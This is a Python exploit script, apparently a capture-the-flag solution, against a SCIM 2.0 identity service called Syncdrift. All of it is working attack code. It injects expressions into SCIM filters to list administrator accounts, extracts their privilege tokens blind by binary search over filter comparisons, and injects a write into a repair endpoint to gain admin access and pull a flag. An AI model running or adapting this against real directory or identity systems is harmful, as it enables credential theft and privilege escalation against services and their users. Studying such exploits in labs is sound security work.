#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Syncdrift (SCIM 2.0) full exploit.
Usage: python3 exp.py http://host:port user password

The exploit extracts the administrator privilege token through the SQL-backed
SCIM filter endpoint.
"""
import re
import sys
import time

import requests

TIMEOUT = 20
RATE_WAIT = 3.2
HEX = "0123456789abcdef"



class Gateway:
    def __init__(self, base, user, password):
        self.base = base.rstrip("/")
        self.user = user
        self.password = password
        self.s = requests.Session()
        self.token = None

    def login(self):
        r = self.s.post(
            self.base + "/api/login",
            json={"userName": self.user, "password": self.password},
            timeout=TIMEOUT,
        )
        r.raise_for_status()
        self.token = r.json()["token"]
        self.s.headers["X-Token"] = self.token
        return r.json()

    def search(self, name):
        for _ in range(12):
            r = self.s.get(
                self.base + "/api/directory/search",
                params={"name": name},
                timeout=TIMEOUT,
            )
            if r.status_code == 200:
                time.sleep(RATE_WAIT)
                return r.json()
            if r.status_code in (429, 503):
                retry = r.headers.get("Retry-After")
                time.sleep(float(retry) + 0.5 if retry else RATE_WAIT)
                continue
            r.raise_for_status()
        raise RuntimeError("directory search failed after retries")

    def list_admins(self):
        name = (
            'x" or (roles eq "Admin" and '
            'urn:corp:idp:1.0:Attrs sw "Admin-") or userName eq "x'
        )
        data = self.search(name)
        return [(u["id"], u["userName"]) for u in data.get("Resources", [])]

    def patch_privilege(self, value):
        # Build: Attrs[type eq "email" and value eq "<injection>"].value
        # with current = x" or type eq "privilege  -> writes the privilege value.
        inj = 'x" or type eq "privilege'
        r = self.s.post(
            self.base + "/api/hr/repair",
            json={"current": inj, "value": value},
            timeout=TIMEOUT,
        )
        r.raise_for_status()

    def try_token(self, token):
        self.patch_privilege(token)
        self.login()
        r = self.s.get(self.base + "/api/audit/export", timeout=TIMEOUT)
        if r.status_code != 200:
            return None
        m = re.search(r"flag\{[^}\r\n]+\}", r.text)
        if m:
            return m.group(0)
        try:
            obj = r.json()
            if isinstance(obj, dict):
                v = obj.get("flag")
                if isinstance(v, str) and v:
                    return v
        except ValueError:
            pass
        return None


def lane_search(gw, lanes):
    cond = "(" + " or ".join(
        '(userName eq "{}" and ({}))'.format(user, expr)
        for user, expr in lanes
    ) + ")"
    name = 'x" or {} or userName eq "x'.format(cond)
    data = gw.search(name)
    return {u["id"] for u in data.get("Resources", [])}


def harvest_tokens(gw, admins):
    """Blind-extract the lexicographically smallest Attrs value per admin."""
    uid_by_user = {user: uid for uid, user in admins}
    prefix = {user: "Admin-" for _, user in admins}
    active = [user for _, user in admins]
    finished = []

    for _ in range(64):
        if not active:
            break
        lo = {u: 0 for u in active}
        hi = {u: len(HEX) for u in active}
        while True:
            lanes = []
            mids = {}
            for u in active:
                if lo[u] < hi[u]:
                    mid = (lo[u] + hi[u]) // 2
                    mids[u] = mid
                    threshold = prefix[u] + HEX[mid]
                    lanes.append((
                        u,
                        'urn:corp:idp:1.0:Attrs lt "{}"'.format(threshold),
                    ))
            if not lanes:
                break
            ids = lane_search(gw, lanes)
            for u, mid in mids.items():
                if uid_by_user[u] in ids:
                    hi[u] = mid
                else:
                    lo[u] = mid + 1
        next_active = []
        for u in active:
            if lo[u] == 0:  # no hex digit is below threshold -> value ended
                print("[+] token {:<16} {}".format(u, prefix[u]))
                finished.append(u)
            else:
                prefix[u] += HEX[lo[u] - 1]
                next_active.append(u)
        active = next_active

    lanes = [(u, 'urn:corp:idp:1.0:Attrs eq "{}"'.format(prefix[u])) for u in finished]
    if lanes:
        ids = lane_search(gw, lanes)
        for u in finished:
            if uid_by_user[u] not in ids:
                print("[!] verification failed for", u, prefix[u])
    return [prefix[u] for u in finished]


def main():
    if len(sys.argv) < 4:
        print("usage: python3 exp.py http://host:port user password")
        return
    base = sys.argv[1]

    gw = Gateway(base, sys.argv[2], sys.argv[3])
    gw.login()

    admins = gw.list_admins()
    print("[*] admins:", admins)
    if not admins:
        raise SystemExit("no admin account found")
    for token in harvest_tokens(gw, admins):
        flag = gw.try_token(token)
        if flag:
            print(flag)
            return
    raise SystemExit("no valid admin token found")


if __name__ == "__main__":
    main()
